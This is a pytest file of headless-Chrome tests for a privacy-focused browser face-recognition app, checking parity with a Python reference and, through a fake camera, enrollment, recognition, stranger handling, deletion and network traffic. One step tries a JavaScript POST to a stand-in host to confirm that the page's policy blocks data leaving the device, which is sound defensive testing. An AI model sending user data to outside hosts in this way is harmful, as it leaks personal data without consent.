"""Browser tests in headless Google Chrome (system install, via Playwright):

  * parity: the browser pipeline vs the Python reference (web/fixtures, made by
    web/tools/make_fixtures.py): embedder cosine >= 0.99, identical alignment, identical decisions;
  * privacy, end to end with a fake camera: enroll a person, recognise them, show a stranger,
    delete the person, while recording every network request and inspecting every storage area.

    python -m pytest -q web/tests/test_web.py          (from the project root, in .venv)
"""
import os
import socket
import sys
import threading
import time

import cv2
import pytest

WEB = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
FX = os.path.join(WEB, "fixtures")
sys.path.insert(0, WEB)
from serve import make_server  # noqa: E402

pw_api = pytest.importorskip("playwright.sync_api")

FAKE_CAM = ["--use-fake-ui-for-media-stream", "--use-fake-device-for-media-stream"]
PROFILE_KEYS = sorted(["id", "name", "relationship", "modelVersion", "consentAt", "dim", "count", "embeddings",
                       "thumbnail"])

STORAGE_JS = """async () => {
  const out = { local: localStorage.length, session: sessionStorage.length, cookies: document.cookie,
                caches: await caches.keys(), sw: (await navigator.serviceWorker.getRegistrations()).length,
                dbs: (await indexedDB.databases()).map((d) => d.name), opfs: [] };
  for await (const [n] of (await navigator.storage.getDirectory()).entries()) out.opfs.push(n);
  out.profiles = await new Promise((res, rej) => {
    const r = indexedDB.open("rekindle");
    r.onerror = () => rej(r.error);
    r.onsuccess = () => {
      const db = r.result;
      if (!db.objectStoreNames.contains("profiles")) { db.close(); res([]); return; }
      const q = db.transaction("profiles").objectStore("profiles").getAll();
      q.onsuccess = () => { db.close(); res(q.result.map((p) => ({ keys: Object.keys(p).sort(), name: p.name,
        count: p.count, dim: p.dim, embLen: p.embeddings.length, embType: p.embeddings.constructor.name,
        thumbLen: p.thumbnail ? p.thumbnail.length : 0, modelVersion: p.modelVersion }))); };
    };
  });
  return out;
}"""


@pytest.fixture(scope="module")
def origin():
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        port = s.getsockname()[1]
    srv = make_server("127.0.0.1", port)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    yield f"http://127.0.0.1:{port}"
    srv.shutdown()


@pytest.fixture(scope="module")
def pw():
    with pw_api.sync_playwright() as p:
        yield p


def wait(page, expr, timeout=120):
    """Poll with evaluate (CDP): the app's CSP forbids the string-eval Playwright's wait_for_function uses."""
    t0 = time.time()
    while time.time() - t0 < timeout:
        v = page.evaluate(expr)
        if v:
            return v
        time.sleep(0.25)
    raise TimeoutError(f"{expr} (status: {page.inner_text('#status')})")


def mjpeg(path, frames):
    with open(path, "wb") as f:
        for p in frames:
            ok, buf = cv2.imencode(".jpg", cv2.imread(p), [cv2.IMWRITE_JPEG_QUALITY, 95])
            f.write(buf.tobytes())
    return path


# ----------------------------------------------------------------------------- parity
def test_parity_with_python(pw, origin):
    b = pw.chromium.launch(channel="chrome", headless=True)
    try:
        page = b.new_page()
        page.goto(f"{origin}/parity.html")
        r = wait(page, "window.__parity && window.__parity.done && window.__parity", timeout=900)
        assert "error" not in r, r.get("error")
        s = r["summary"]
        assert s["crossOriginIsolated"]
        assert s["cos_model"]["min"] >= 0.99                 # handover target: embedder parity cosine >= 0.99
        assert s["warp_max_abs_diff"]["max"] == 0              # alignment reproduces PIL exactly
        assert s["detected"] == s["images"]
        assert s["landmark_err_px"]["max"] < 0.5
        assert s["cos_end_to_end"]["min"] >= 0.99
        assert s["gate_agreement"] == 1
        assert s["clip_decision_agreement"] == 1               # same overlay decision on every frame
        assert s["clip_wrong_names_js"] == 0
    finally:
        b.close()


# ----------------------------------------------------------------------------- privacy end to end
def test_privacy_end_to_end(pw, origin, tmp_path):
    seq = sorted(os.listdir(os.path.join(FX, "seq")))
    cams = {
        "enroll": mjpeg(str(tmp_path / "enroll.mjpeg"),
                        [os.path.join(FX, "enroll_p0", f) for f in sorted(os.listdir(os.path.join(FX, "enroll_p0")))]),
        "known": mjpeg(str(tmp_path / "known.mjpeg"), [os.path.join(FX, "seq", f) for f in seq[0:20]]),
        "stranger": mjpeg(str(tmp_path / "stranger.mjpeg"), [os.path.join(FX, "seq", f) for f in seq[24:44]]),
    }
    user_dir = str(tmp_path / "chrome-profile")
    requests = []

    def session(cam):
        ctx = pw.chromium.launch_persistent_context(
            user_dir, channel="chrome", headless=True, args=FAKE_CAM + [f"--use-file-for-fake-video-capture={cam}"])
        ctx.on("request", lambda r: requests.append((time.time(), r.url, r.resource_type)))
        page = ctx.pages[0] if ctx.pages else ctx.new_page()
        page.on("dialog", lambda d: d.accept())
        resp = page.goto(f"{origin}/index.html?autostart")
        assert "connect-src 'self'" in resp.headers["content-security-policy"]
        wait(page, "window.__rekindle && window.__rekindle.ready && window.__rekindle.frames > 5")
        return ctx, page

    # 1. enroll from the camera, with consent
    ctx, page = session(cams["enroll"])
    page.fill("#fName", "Ada")
    page.fill("#fRel", "daughter")
    page.check("#fConsent")
    t_ready = time.time()
    page.click("#btnEnroll")
    msg = wait(page, "document.getElementById('enrollMsg').textContent", timeout=60)
    assert "added" in msg, msg
    st = page.evaluate(STORAGE_JS)
    assert len(st["profiles"]) == 1
    p = st["profiles"][0]
    assert p["keys"] == PROFILE_KEYS                                     # nothing else is stored
    assert 5 <= p["count"] <= 8 and p["dim"] == 512 and p["embLen"] == p["count"] * 512
    assert p["embType"] == "Float32Array"
    assert p["thumbLen"] == 112 * 112 * 3                                 # exactly one 112x112 thumbnail
    assert p["modelVersion"] == "arcface-w600k_mbf"
    assert st["dbs"] == ["rekindle"] and st["local"] == 0 and st["session"] == 0
    assert st["caches"] == [] and st["sw"] == 0 and st["opfs"] == [] and st["cookies"] == ""
    # the page cannot send data anywhere else, even if code tried
    blocked = page.evaluate("""async () => { try { await fetch('https://example.com/upload', {method: 'POST', body: 'x'});
                                return 'sent'; } catch (e) { return 'blocked'; } }""")
    assert blocked == "blocked"
    ctx.close()
    assert not [r for r in requests if r[0] > t_ready], "network request during enrollment"

    # 2. the enrolled person is named, nobody else is
    ctx, page = session(cams["known"])
    t_ready = time.time()
    s = wait(page, "window.__rekindle.frames >= 60 && window.__rekindle")
    assert s["states"]["known"] > 0 and list(s["named"]) == [p_id := list(s["named"])[0]]
    assert set(s.keys()) == {"ready", "frames", "states", "named", "last", "latency"}   # counters only, no pixels
    ctx.close()
    assert not [r for r in requests if r[0] > t_ready], "network request during recognition"

    # 3. a stranger: never named, and nothing about them is stored
    ctx, page = session(cams["stranger"])
    t_ready = time.time()
    s = wait(page, "window.__rekindle.frames >= 60 && window.__rekindle")
    assert s["named"] == {} and s["states"]["unsure"] > 0
    st2 = page.evaluate(STORAGE_JS)
    assert st2["profiles"] == st["profiles"] and st2["dbs"] == ["rekindle"] and st2["caches"] == [] and st2["opfs"] == []
    assert not [r for r in requests if r[0] > t_ready], "network request while a stranger was in view"

    # 4. deleting the person removes their embeddings and thumbnail
    page.click("#people button.danger")
    wait(page, "document.getElementById('noPeople').hidden === false", timeout=10)
    assert page.evaluate(STORAGE_JS)["profiles"] == []
    ctx.close()

    # every request of every session went to the app's own origin
    foreign = [u for _, u, _ in requests if not (u.startswith(origin) or u.startswith("data:") or u.startswith("blob:"))]
    assert foreign == [], foreign
    assert p_id
